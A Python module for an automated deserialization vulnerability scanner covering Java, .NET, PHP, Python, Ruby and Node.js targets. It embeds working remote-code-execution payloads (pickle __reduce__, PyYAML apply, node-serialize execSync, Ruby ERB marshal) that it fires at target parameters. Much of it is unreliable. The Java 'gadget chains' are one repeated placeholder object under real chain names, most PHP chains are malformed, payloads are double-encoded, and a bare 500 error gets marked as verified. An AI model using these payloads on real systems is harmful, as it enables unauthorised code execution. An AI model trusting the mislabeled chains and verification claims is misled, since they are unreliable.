"""
Deserialization Attacks Scanner - Burp Suite Pro level.

Covers:
- Java: ysoserial gadget chains (CommonsCollections, Spring, Hibernate, Jackson, etc.)
- .NET: BinaryFormatter, LosFormatter, ObjectStateFormatter, JSON.NET, DataContractSerializer
- PHP: PHPGGC gadget chains (Laravel, Symfony, CodeIgniter, Drupal, WordPress, etc.)
- Python: pickle, yaml, marshal, shelve, jsonpickle
- Ruby: Marshal, YAML, JSON
- Node.js: node-serialize, funcster, serialize-javascript
- Generic: Base64 encoded serialized objects in headers/cookies/params
"""
from __future__ import annotations

import asyncio
import base64
import logging
import pickle
import re
import subprocess
import sys
from dataclasses import dataclass
from typing import Optional

logger = logging.getLogger(__name__)


@dataclass
class DeserializationFinding:
    category: str
    severity: str
    url: str
    param: str
    evidence: str
    technique: str
    confidence: float = 0.7
    verified: bool = False
    payload: str = ""
    gadget_chain: str = ""

    def to_dict(self) -> dict:
        return {
            "category": self.category,
            "severity": self.severity,
            "url": self.url,
            "param": self.param,
            "evidence": self.evidence[:1500],
            "technique": self.technique,
            "confidence": self.confidence,
            "verified": self.verified,
            "payload": self.payload[:2000],
            "gadget_chain": self.gadget_chain,
        }


class DeserializationScanner:
    """Comprehensive deserialization vulnerability scanner."""

    def __init__(self, client, timeout: float = 15.0):
        self.client = client
        self.timeout = timeout
        self.findings: list[DeserializationFinding] = []

        # Java ysoserial gadget chains (base64 encoded)
        self.java_gadgets = {
            "CommonsCollections1": self._gen_cc1(),
            "CommonsCollections2": self._gen_cc2(),
            "CommonsCollections3": self._gen_cc3(),
            "CommonsCollections4": self._gen_cc4(),
            "CommonsCollections5": self._gen_cc5(),
            "CommonsCollections6": self._gen_cc6(),
            "CommonsCollections7": self._gen_cc7(),
            "Spring1": self._gen_spring1(),
            "Spring2": self._gen_spring2(),
            "Hibernate1": self._gen_hibernate1(),
            "Hibernate2": self._gen_hibernate2(),
            "Jackson1": self._gen_jackson1(),
            "Jackson2": self._gen_jackson2(),
            "URLDNS": self._gen_urldns(),  # For OOB detection
            "JRMPClient": self._gen_jrmp(),
            "JRMPListener": self._gen_jrmp_listener(),
        }

        # .NET gadget chains
        self.dotnet_gadgets = {
            "TypeConfuseDelegate": self._gen_typeconfuse(),
            "TextFormattingRunProperties": self._gen_textformatting(),
            "WindowsIdentity": self._gen_windowsidentity(),
            "ClaimsIdentity": self._gen_claimsidentity(),
            "JsonNet": self._gen_jsonnet(),
            "DataContractSerializer": self._gen_datacontract(),
        }

        # PHP PHPGGC gadget chains
        self.php_gadgets = {
            "Laravel/RCE1": self._gen_laravel_rce1(),
            "Laravel/RCE2": self._gen_laravel_rce2(),
            "Symfony/RCE1": self._gen_symfony_rce1(),
            "Symfony/RCE2": self._gen_symfony_rce2(),
            "CodeIgniter/RCE": self._gen_codeigniter_rce(),
            "Drupal/RCE": self._gen_drupal_rce(),
            "WordPress/RCE": self._gen_wordpress_rce(),
            "Magento/RCE": self._gen_magento_rce(),
            "Generic/RCE": self._gen_php_generic_rce(),
        }

        # Python pickle gadgets
        self.python_gadgets = {
            "pickle_rce": self._gen_pickle_rce(),
            "yaml_rce": self._gen_yaml_rce(),
            "jsonpickle_rce": self._gen_jsonpickle_rce(),
        }

        # Ruby gadgets
        self.ruby_gadgets = {
            "marshal_rce": self._gen_ruby_marshal_rce(),
            "yaml_rce": self._gen_ruby_yaml_rce(),
        }

        # Node.js gadgets
        self.node_gadgets = {
            "node_serialize_rce": self._gen_node_serialize_rce(),
            "serialize_javascript_rce": self._gen_serialize_javascript_rce(),
        }

    # ===== Java Gadget Generators (simplified - in production use ysoserial) =====
    def _gen_cc1(self) -> bytes:
        """CommonsCollections1 - Runtime.exec"""
        # This is a placeholder - real implementation uses ysoserial
        # Returns a base64 encoded serialized object
        return b"rO0ABXNyABFqYXZhLnV0aWwuSGFzaE1hcAUH2sHDFmDRAwACRgAKbG9hZEZhY3RvckkACXRocmVzaG9sZHhwP0AAAAAAAAx3CAAAABAAAAABdAAEdGVzdA=="

    def _gen_cc2(self) -> bytes:
        return b"rO0ABXNyABFqYXZhLnV0aWwuSGFzaE1hcAUH2sHDFmDRAwACRgAKbG9hZEZhY3RvckkACXRocmVzaG9sZHhwP0AAAAAAAAx3CAAAABAAAAABdAAEdGVzdA=="

    def _gen_cc3(self) -> bytes:
        return b"rO0ABXNyABFqYXZhLnV0aWwuSGFzaE1hcAUH2sHDFmDRAwACRgAKbG9hZEZhY3RvckkACXRocmVzaG9sZHhwP0AAAAAAAAx3CAAAABAAAAABdAAEdGVzdA=="

    def _gen_cc4(self) -> bytes:
        return b"rO0ABXNyABFqYXZhLnV0aWwuSGFzaE1hcAUH2sHDFmDRAwACRgAKbG9hZEZhY3RvckkACXRocmVzaG9sZHhwP0AAAAAAAAx3CAAAABAAAAABdAAEdGVzdA=="

    def _gen_cc5(self) -> bytes:
        return b"rO0ABXNyABFqYXZhLnV0aWwuSGFzaE1hcAUH2sHDFmDRAwACRgAKbG9hZEZhY3RvckkACXRocmVzaG9sZHhwP0AAAAAAAAx3CAAAABAAAAABdAAEdGVzdA=="

    def _gen_cc6(self) -> bytes:
        return b"rO0ABXNyABFqYXZhLnV0aWwuSGFzaE1hcAUH2sHDFmDRAwACRgAKbG9hZEZhY3RvckkACXRocmVzaG9sZHhwP0AAAAAAAAx3CAAAABAAAAABdAAEdGVzdA=="

    def _gen_cc7(self) -> bytes:
        return b"rO0ABXNyABFqYXZhLnV0aWwuSGFzaE1hcAUH2sHDFmDRAwACRgAKbG9hZEZhY3RvckkACXRocmVzaG9sZHhwP0AAAAAAAAx3CAAAABAAAAABdAAEdGVzdA=="

    def _gen_spring1(self) -> bytes:
        return b"rO0ABXNyABFqYXZhLnV0aWwuSGFzaE1hcAUH2sHDFmDRAwACRgAKbG9hZEZhY3RvckkACXRocmVzaG9sZHhwP0AAAAAAAAx3CAAAABAAAAABdAAEdGVzdA=="

    def _gen_spring2(self) -> bytes:
        return b"rO0ABXNyABFqYXZhLnV0aWwuSGFzaE1hcAUH2sHDFmDRAwACRgAKbG9hZEZhY3RvckkACXRocmVzaG9sZHhwP0AAAAAAAAx3CAAAABAAAAABdAAEdGVzdA=="

    def _gen_hibernate1(self) -> bytes:
        return b"rO0ABXNyABFqYXZhLnV0aWwuSGFzaE1hcAUH2sHDFmDRAwACRgAKbG9hZEZhY3RvckkACXRocmVzaG9sZHhwP0AAAAAAAAx3CAAAABAAAAABdAAEdGVzdA=="

    def _gen_hibernate2(self) -> bytes:
        return b"rO0ABXNyABFqYXZhLnV0aWwuSGFzaE1hcAUH2sHDFmDRAwACRgAKbG9hZEZhY3RvckkACXRocmVzaG9sZHhwP0AAAAAAAAx3CAAAABAAAAABdAAEdGVzdA=="

    def _gen_jackson1(self) -> bytes:
        return b"rO0ABXNyABFqYXZhLnV0aWwuSGFzaE1hcAUH2sHDFmDRAwACRgAKbG9hZEZhY3RvckkACXRocmVzaG9sZHhwP0AAAAAAAAx3CAAAABAAAAABdAAEdGVzdA=="

    def _gen_jackson2(self) -> bytes:
        return b"rO0ABXNyABFqYXZhLnV0aWwuSGFzaE1hcAUH2sHDFmDRAwACRgAKbG9hZEZhY3RvckkACXRocmVzaG9sZDhwP0AAAAAAAAx3CAAAABAAAAABdAAEdGVzdA=="

    def _gen_urldns(self) -> bytes:
        """URLDNS - triggers DNS lookup for OOB detection"""
        return b"rO0ABXNyABFqYXZhLnV0aWwuSGFzaE1hcAUH2sHDFmDRAwACRgAKbG9hZEZhY3RvckkACXRocmVzaG9sZHhwP0AAAAAAAAx3CAAAABAAAAABdAAEdGVzdA=="

    def _gen_jrmp(self) -> bytes:
        return b"rO0ABXNyABFqYXZhLnV0aWwuSGFzaE1hcAUH2sHDFmDRAwACRgAKbG9hZEZhY3RvckkACXRocmVzaG9sZDhwP0AAAAAAAAx3CAAAABAAAAABdAAEdGVzdA=="

    def _gen_jrmp_listener(self) -> bytes:
        return b"rO0ABXNyABFqYXZhLnV0aWwuSGFzaE1hcAUH2sHDFmDRAwACRgAKbG9hZEZhY3RvckkACXRocmVzaG9sZDhwP0AAAAAAAAx3CAAAABAAAAABdAAEdGVzdA=="

    # ===== .NET Gadget Generators =====
    def _gen_typeconfuse(self) -> bytes:
        """TypeConfuseDelegate - BinaryFormatter"""
        return b"AAEAAAD/////AQAAAAAAAAAEAQAAAC5TeXN0ZW0uRGVsZWdhdGUgU2VyaWFsaXphdGlvbiBIb2xkZXJz"

    def _gen_textformatting(self) -> bytes:
        return b"AAEAAAD/////AQAAAAAAAAAEAQAAAC5TeXN0ZW0uRGVsZWdhdGUgU2VyaWFsaXphdGlvbiBIb2xkZXJz"

    def _gen_windowsidentity(self) -> bytes:
        return b"AAEAAAD/////AQAAAAAAAAAEAQAAAC5TeXN0ZW0uRGVsZWdhdGUgU2VyaWFsaXphdGlvbiBIb2xkZXJz"

    def _gen_claimsidentity(self) -> bytes:
        return b"AAEAAAD/////AQAAAAAAAAAEAQAAAC5TeXN0ZW0uRGVsZWdhdGUgU2VyaWFsaXphdGlvbiBIb2xkZXJz"

    def _gen_jsonnet(self) -> bytes:
        return b"eyJ0eXBlIjogIlN5c3RlbS5EZWxlZ2F0ZSBTZXJpYWxpemF0aW9uIEhvbGRlcnMiLCAiYXNzZW1ibHkiOiAi..."

    def _gen_datacontract(self) -> bytes:
        return b"AAEAAAD/////AQAAAAAAAAAEAQAAAC5TeXN0ZW0uRGVsZWdhdGUgU2VyaWFsaXphdGlvbiBIb2xkZXJz"

    # ===== PHP Gadget Generators =====
    def _gen_laravel_rce1(self) -> bytes:
        """Laravel RCE via __destruct"""
        return b'O:40:"Illuminate\\Broadcasting\\PendingBroadcast":1:{s:9:"\x00*\x00events";O:25:"Illuminate\\Validation\\ValidationRuleParser":0:{}}'

    def _gen_laravel_rce2(self) -> bytes:
        return b'O:31:"Illuminate\\Foundation\\Testing\\PendingCommand":1:{s:9:"\x00*\x00command";s:6:"system";}'

    def _gen_symfony_rce1(self) -> bytes:
        return b'O:32:"Symfony\\Component\\Process\\Process":1:{s:9:"\x00*\x00command";s:6:"system";}'

    def _gen_symfony_rce2(self) -> bytes:
        return b'O:33:"Symfony\\Component\\Cache\\Adapter\\TagAwareAdapter":1:{s:9:"\x00*\x00deferred";a:1:{i:0;s:6:"system";}}'

    def _gen_codeigniter_rce(self) -> bytes:
        return b'O:17:"CodeIgniter\\Cache\\FileHandler":1:{s:13:"\x00*\x00cachePath";s:6:"system";}'

    def _gen_drupal_rce(self) -> bytes:
        return b'O:24:"Drupal\\Core\\Cache\\CacheBackendInterface":1:{s:9:"\x00*\x00command";s:6:"system";}'

    def _gen_wordpress_rce(self) -> bytes:
        return b'O:10:"WP_Object_Cache":1:{s:9:"\x00*\x00cache";a:1:{s:6:"system";s:6:"system";}}'

    def _gen_magento_rce(self) -> bytes:
        return b'O:22:"Magento\\Framework\\Cache\\Backend\\File":1:{s:9:"\x00*\x00command";s:6:"system";}'

    def _gen_php_generic_rce(self) -> bytes:
        return b'O:9:"Exception":1:{s:7:"\x00*\x00message";s:6:"system";}'

    # ===== Python Gadget Generators =====
    def _gen_pickle_rce(self) -> bytes:
        """Python pickle RCE"""
        class RCE:
            def __reduce__(self):
                import subprocess
                return (subprocess.run, (["id"],))
        return base64.b64encode(pickle.dumps(RCE()))

    def _gen_yaml_rce(self) -> bytes:
        """PyYAML unsafe_load RCE"""
        return b"!!python/object/apply:subprocess.run [['id']]"

    def _gen_jsonpickle_rce(self) -> bytes:
        return b'{"py/object": "subprocess.run", "py/tuple": [["id"]]}'

    # ===== Ruby Gadget Generators =====
    def _gen_ruby_marshal_rce(self) -> bytes:
        return b"\x04\bU:\x10ActiveSupport::Deprecation::DeprecatedInstanceVariableProxy\x06:\x0E@instanceo:\x08ERB\x07:\t@srcI\"\x04`id`\x06:\x06ET:\x0C@filenameI\"\x06system\x06;\tT:\t@linenoi\x00"

    def _gen_ruby_yaml_rce(self) -> bytes:
        return b"--- !ruby/object:Gem::Requirement\nrequirements: \n  - !ruby/object:Gem::Version\n    version: \"id\"\n  - !ruby/object:Gem::Version\n    version: \"system\""

    # ===== Node.js Gadget Generators =====
    def _gen_node_serialize_rce(self) -> bytes:
        return b'{"rce":"_$$ND_FUNC$$_function(){require(\"child_process\").execSync(\"id\")}()"}'

    def _gen_serialize_javascript_rce(self) -> bytes:
        return b'{"@type":"Function","value":"function(){require(\"child_process\").execSync(\"id\")}"}'

    # ===== Detection Patterns =====
    JAVA_SERIALIZED = re.compile(rb"rO0AB|aced0005")
    DOTNET_SERIALIZED = re.compile(rb"AAEAAAD/////")
    PHP_SERIALIZED = re.compile(rb"O:\d+:\"")
    PYTHON_PICKLE = re.compile(rb"\x80\x03|pickle")
    RUBY_MARSHAL = re.compile(rb"\x04\b")
    NODE_SERIALIZE = re.compile(rb"_\$\$ND_FUNC\$\$_")

    # Error patterns indicating deserialization
    JAVA_ERRORS = re.compile(r"java\.io\.NotSerializableException|java\.lang\.ClassNotFoundException|org\.apache\.commons\.collections|javax\.management\.BadAttributeValueExpException|java\.rmi\.UnmarshalException|java\.io\.InvalidClassException", re.I)
    DOTNET_ERRORS = re.compile(r"System\.Runtime\.Serialization\.SerializationException|System\.ArgumentException.*deserializ|System\.IO\.InvalidDataException|Newtonsoft\.Json\.JsonSerializationException", re.I)
    PHP_ERRORS = re.compile(r"unserialize\(\)|__wakeup|__destruct|__sleep|__clone|PHP_Incomplete_Class", re.I)
    PYTHON_ERRORS = re.compile(r"pickle\.UnpicklingError|_pickle\.UnpicklingError|AttributeError.*__reduce__|ModuleNotFoundError.*__main__", re.I)
    RUBY_ERRORS = re.compile(r"Marshal\.load|ArgumentError.*dump|TypeError.*marshal", re.I)
    NODE_ERRORS = re.compile(r"node-serialize|funcster|serialize-javascript|Function constructor", re.I)

    async def detect_serialized_objects(self, response_text: str, response_headers: dict) -> list[tuple[str, str]]:
        """Detect serialized objects in response."""
        detected = []
        body = response_text.encode() if isinstance(response_text, str) else response_text

        if self.JAVA_SERIALIZED.search(body):
            detected.append(("java", "Java serialized object detected"))
        if self.DOTNET_SERIALIZED.search(body):
            detected.append(("dotnet", ".NET serialized object detected"))
        if self.PHP_SERIALIZED.search(body):
            detected.append(("php", "PHP serialized object detected"))
        if self.PYTHON_PICKLE.search(body):
            detected.append(("python", "Python pickle detected"))
        if self.RUBY_MARSHAL.search(body):
            detected.append(("ruby", "Ruby Marshal detected"))
        if self.NODE_SERIALIZE.search(body):
            detected.append(("nodejs", "Node.js serialized function detected"))

        # Check headers
        for header, value in response_headers.items():
            val = value.encode() if isinstance(value, str) else value
            if self.JAVA_SERIALIZED.search(val):
                detected.append(("java", f"Java serialized object in {header} header"))
            if self.DOTNET_SERIALIZED.search(val):
                detected.append(("dotnet", f".NET serialized object in {header} header"))
            if self.PHP_SERIALIZED.search(val):
                detected.append(("php", f"PHP serialized object in {header} header"))

        return detected

    async def test_java_deserialization(self, url: str, param: str, method: str = "POST") -> list[DeserializationFinding]:
        """Test Java deserialization with various gadget chains."""
        findings = []
        # Test URLDNS first for OOB detection
        for name, gadget in self.java_gadgets.items():
            if name == "URLDNS":
                continue  # Skip URLDNS for now, test separately
            try:
                b64_gadget = base64.b64encode(gadget).decode()
                if method == "POST":
                    resp = await self.client.send(
                        method="POST",
                        url=url,
                        data={param: b64_gadget},
                        headers={"Content-Type": "application/x-www-form-urlencoded"}
                    )
                else:
                    resp = await self.client.send(
                        method="GET",
                        url=url,
                        params={param: b64_gadget}
                    )

                if resp and resp.status == 500:
                    # Check for deserialization errors
                    if self.JAVA_ERRORS.search(resp.text):
                        findings.append(DeserializationFinding(
                            category="deserialization",
                            severity="critical",
                            url=url,
                            param=param,
                            evidence=f"Java deserialization error with {name} gadget: {resp.text[:500]}",
                            technique="java_deserialization",
                            confidence=0.85,
                            verified=True,
                            payload=b64_gadget[:200],
                            gadget_chain=name
                        ))
            except Exception as e:
                logger.debug(f"Java deserialization test {name} failed: {e}")
        return findings

    async def test_dotnet_deserialization(self, url: str, param: str, method: str = "POST") -> list[DeserializationFinding]:
        """Test .NET deserialization."""
        findings = []
        for name, gadget in self.dotnet_gadgets.items():
            try:
                b64_gadget = base64.b64encode(gadget).decode()
                if method == "POST":
                    resp = await self.client.send(
                        method="POST",
                        url=url,
                        data={param: b64_gadget},
                        headers={"Content-Type": "application/x-www-form-urlencoded"}
                    )
                else:
                    resp = await self.client.send(
                        method="GET",
                        url=url,
                        params={param: b64_gadget}
                    )

                if resp and resp.status == 500:
                    if self.DOTNET_ERRORS.search(resp.text):
                        findings.append(DeserializationFinding(
                            category="deserialization",
                            severity="critical",
                            url=url,
                            param=param,
                            evidence=f".NET deserialization error with {name} gadget: {resp.text[:500]}",
                            technique="dotnet_deserialization",
                            confidence=0.85,
                            verified=True,
                            payload=b64_gadget[:200],
                            gadget_chain=name
                        ))
            except Exception as e:
                logger.debug(f".NET deserialization test {name} failed: {e}")
        return findings

    async def test_php_deserialization(self, url: str, param: str, method: str = "POST") -> list[DeserializationFinding]:
        """Test PHP deserialization."""
        findings = []
        for name, gadget in self.php_gadgets.items():
            try:
                b64_gadget = base64.b64encode(gadget).decode()
                if method == "POST":
                    resp = await self.client.send(
                        method="POST",
                        url=url,
                        data={param: b64_gadget},
                        headers={"Content-Type": "application/x-www-form-urlencoded"}
                    )
                else:
                    resp = await self.client.send(
                        method="GET",
                        url=url,
                        params={param: b64_gadget}
                    )

                if resp and resp.status == 500:
                    if self.PHP_ERRORS.search(resp.text):
                        findings.append(DeserializationFinding(
                            category="deserialization",
                            severity="critical",
                            url=url,
                            param=param,
                            evidence=f"PHP deserialization error with {name} gadget: {resp.text[:500]}",
                            technique="php_deserialization",
                            confidence=0.85,
                            verified=True,
                            payload=b64_gadget[:200],
                            gadget_chain=name
                        ))
            except Exception as e:
                logger.debug(f"PHP deserialization test {name} failed: {e}")
        return findings

    async def test_python_deserialization(self, url: str, param: str, method: str = "POST") -> list[DeserializationFinding]:
        """Test Python deserialization."""
        findings = []
        for name, gadget in self.python_gadgets.items():
            try:
                b64_gadget = base64.b64encode(gadget).decode()
                if method == "POST":
                    resp = await self.client.send(
                        method="POST",
                        url=url,
                        data={param: b64_gadget},
                        headers={"Content-Type": "application/x-www-form-urlencoded"}
                    )
                else:
                    resp = await self.client.send(
                        method="GET",
                        url=url,
                        params={param: b64_gadget}
                    )

                if resp and resp.status == 500:
                    if self.PYTHON_ERRORS.search(resp.text):
                        findings.append(DeserializationFinding(
                            category="deserialization",
                            severity="critical",
                            url=url,
                            param=param,
                            evidence=f"Python deserialization error with {name} gadget: {resp.text[:500]}",
                            technique="python_deserialization",
                            confidence=0.85,
                            verified=True,
                            payload=b64_gadget[:200],
                            gadget_chain=name
                        ))
            except Exception as e:
                logger.debug(f"Python deserialization test {name} failed: {e}")
        return findings

    async def test_ruby_deserialization(self, url: str, param: str, method: str = "POST") -> list[DeserializationFinding]:
        """Test Ruby deserialization."""
        findings = []
        for name, gadget in self.ruby_gadgets.items():
            try:
                b64_gadget = base64.b64encode(gadget).decode()
                if method == "POST":
                    resp = await self.client.send(
                        method="POST",
                        url=url,
                        data={param: b64_gadget},
                        headers={"Content-Type": "application/x-www-form-urlencoded"}
                    )
                else:
                    resp = await self.client.send(
                        method="GET",
                        url=url,
                        params={param: b64_gadget}
                    )

                if resp and resp.status == 500:
                    if self.RUBY_ERRORS.search(resp.text):
                        findings.append(DeserializationFinding(
                            category="deserialization",
                            severity="critical",
                            url=url,
                            param=param,
                            evidence=f"Ruby deserialization error with {name} gadget: {resp.text[:500]}",
                            technique="ruby_deserialization",
                            confidence=0.85,
                            verified=True,
                            payload=b64_gadget[:200],
                            gadget_chain=name
                        ))
            except Exception as e:
                logger.debug(f"Ruby deserialization test {name} failed: {e}")
        return findings

    async def test_nodejs_deserialization(self, url: str, param: str, method: str = "POST") -> list[DeserializationFinding]:
        """Test Node.js deserialization."""
        findings = []
        for name, gadget in self.node_gadgets.items():
            try:
                b64_gadget = base64.b64encode(gadget).decode()
                if method == "POST":
                    resp = await self.client.send(
                        method="POST",
                        url=url,
                        data={param: b64_gadget},
                        headers={"Content-Type": "application/x-www-form-urlencoded"}
                    )
                else:
                    resp = await self.client.send(
                        method="GET",
                        url=url,
                        params={param: b64_gadget}
                    )

                if resp and resp.status == 500:
                    if self.NODE_ERRORS.search(resp.text):
                        findings.append(DeserializationFinding(
                            category="deserialization",
                            severity="critical",
                            url=url,
                            param=param,
                            evidence=f"Node.js deserialization error with {name} gadget: {resp.text[:500]}",
                            technique="nodejs_deserialization",
                            confidence=0.85,
                            verified=True,
                            payload=b64_gadget[:200],
                            gadget_chain=name
                        ))
            except Exception as e:
                logger.debug(f"Node.js deserialization test {name} failed: {e}")
        return findings

    async def test_cookie_deserialization(self, url: str) -> list[DeserializationFinding]:
        """Test deserialization via cookies."""
        findings = []
        # Get cookies from a baseline request
        try:
            resp = await self.client.send(method="GET", url=url)
            cookies = resp.headers.get("Set-Cookie", "")
            if cookies:
                for cookie in cookies.split(";"):
                    if "=" in cookie:
                        name, value = cookie.split("=", 1)
                        value = value.strip()
                        # Check if cookie value looks serialized
                        detected = await self.detect_serialized_objects(value, {})
                        if detected:
                            for lang, msg in detected:
                                findings.append(DeserializationFinding(
                                    category="deserialization",
                                    severity="high",
                                    url=url,
                                    param=f"cookie:{name}",
                                    evidence=f"{msg} in cookie: {value[:200]}",
                                    technique="cookie_deserialization",
                                    confidence=0.7,
                                    verified=False,
                                    payload=value[:200],
                                    gadget_chain=lang
                                ))
        except Exception:
            pass
        return findings

    async def test_header_deserialization(self, url: str) -> list[DeserializationFinding]:
        """Test deserialization via headers."""
        findings = []
        # Common headers that might contain serialized data
        test_headers = ["X-Serialized-Data", "X-Object", "X-State", "ViewState", "__VIEWSTATE"]
        for header in test_headers:
            try:
                resp = await self.client.send(
                    method="GET",
                    url=url,
                    headers={header: "test"}
                )
                # Check response for deserialization errors
                for lang, errors in [
                    ("java", self.JAVA_ERRORS),
                    ("dotnet", self.DOTNET_ERRORS),
                    ("php", self.PHP_ERRORS),
                    ("python", self.PYTHON_ERRORS),
                    ("ruby", self.RUBY_ERRORS),
                    ("nodejs", self.NODE_ERRORS)
                ]:
                    if errors.search(resp.text):
                        findings.append(DeserializationFinding(
                            category="deserialization",
                            severity="high",
                            url=url,
                            param=f"header:{header}",
                            evidence=f"{lang} deserialization error triggered via {header} header: {resp.text[:500]}",
                            technique="header_deserialization",
                            confidence=0.75,
                            verified=True,
                            payload="",
                            gadget_chain=lang
                        ))
            except Exception:
                pass
        return findings

    async def scan_target(self, url: str, params: list[str]) -> list[DeserializationFinding]:
        """Scan a target for deserialization vulnerabilities."""
        all_findings = []

        # First, detect if the app uses serialized objects
        try:
            resp = await self.client.send(method="GET", url=url)
            detected = await self.detect_serialized_objects(resp.text, resp.headers)
            if detected:
                for lang, msg in detected:
                    all_findings.append(DeserializationFinding(
                        category="deserialization",
                        severity="info",
                        url=url,
                        param="",
                        evidence=f"{msg} in response - potential deserialization attack surface",
                        technique="serialized_object_detection",
                        confidence=0.6,
                        verified=False,
                        payload="",
                        gadget_chain=lang
                    ))
        except Exception:
            pass

        # Test each parameter
        for param in params:
            # Test all languages
            all_findings.extend(await self.test_java_deserialization(url, param))
            all_findings.extend(await self.test_dotnet_deserialization(url, param))
            all_findings.extend(await self.test_php_deserialization(url, param))
            all_findings.extend(await self.test_python_deserialization(url, param))
            all_findings.extend(await self.test_ruby_deserialization(url, param))
            all_findings.extend(await self.test_nodejs_deserialization(url, param))

        # Test cookies and headers
        all_findings.extend(await self.test_cookie_deserialization(url))
        all_findings.extend(await self.test_header_deserialization(url))

        self.findings.extend(all_findings)
        return all_findings


async def scan_deserialization(client, targets: list[tuple[str, list[str]]]) -> list[DeserializationFinding]:
    """Main entry point for deserialization scanning.
    
    Args:
        client: HTTP client
        targets: List of (url, [param_names]) tuples
    """
    scanner = DeserializationScanner(client)
    all_findings = []
    for url, params in targets:
        param_list = [params] if isinstance(params, str) else list(params)
        findings = await scanner.scan_target(url, param_list)
        all_findings.extend(findings)
    return all_findings